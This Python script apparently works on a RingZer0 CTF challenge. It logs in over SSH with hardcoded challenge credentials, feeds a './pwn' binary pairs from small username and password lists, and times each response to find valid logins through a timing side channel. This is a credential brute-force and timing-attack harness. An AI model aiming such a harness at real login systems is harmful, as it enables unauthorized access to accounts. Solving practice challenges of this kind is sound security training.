#!/usr/bin/env python3
import paramiko
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10162
USER = "pwnme"
PASS = "6Kohr84Vsa"

def connect():
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect(HOST, PORT, USER, PASS, timeout=10, allow_agent=False, look_for_keys=False)
    return c

def run(c, u, p, timeout=3):
    cmd = "./pwn"
    chan = c.get_transport().open_session()
    chan.exec_command(cmd)
    payload = (u + "\n" + p + "\n").encode()
    t0 = time.perf_counter()
    chan.sendall(payload)
    chan.shutdown_write()
    out = b""
    err = b""
    deadline = time.time() + timeout
    while time.time() < deadline:
        if chan.recv_ready():
            out += chan.recv(4096)
        if chan.recv_stderr_ready():
            err += chan.recv_stderr(4096)
        if chan.exit_status_ready():
            break
        time.sleep(0.01)
    if not chan.exit_status_ready():
        chan.close()
        rc = None
    else:
        rc = chan.recv_exit_status()
    while chan.recv_ready():
        out += chan.recv(4096)
    dt = time.perf_counter() - t0
    return dt, rc, out.decode("latin-1", "replace"), err.decode("latin-1", "replace")

def main():
    c = connect()
    users = ["admin", "root", "pwnme", "user", "test", "guest", "ringzer0", "mr.un1k0d3r", "guilt"]
    pwds = ["x", "admin", "root", "pwnme", "password", "Password", "123456", "6Kohr84Vsa", "guest", "test", "ringzer0", ""]
    print("[user baseline]")
    for u in users:
        vals = [run(c, u, "x")[0] for _ in range(3)]
        dt, rc, out, err = run(c, u, "x")
        print(f"{u!r}: times={[round(v,4) for v in vals]} rc={rc} out={out.replace(chr(10),'|')[:180]}")
    print("[common matrix]")
    for u in users:
        for p in pwds:
            dt, rc, out, err = run(c, u, p)
            if "Wrong username / password" not in out or dt > 0.2:
                print(f"{u!r}:{p!r} dt={dt:.4f} rc={rc} out={out.replace(chr(10),'|')[:240]}")
    c.close()

if __name__ == "__main__":
    main()
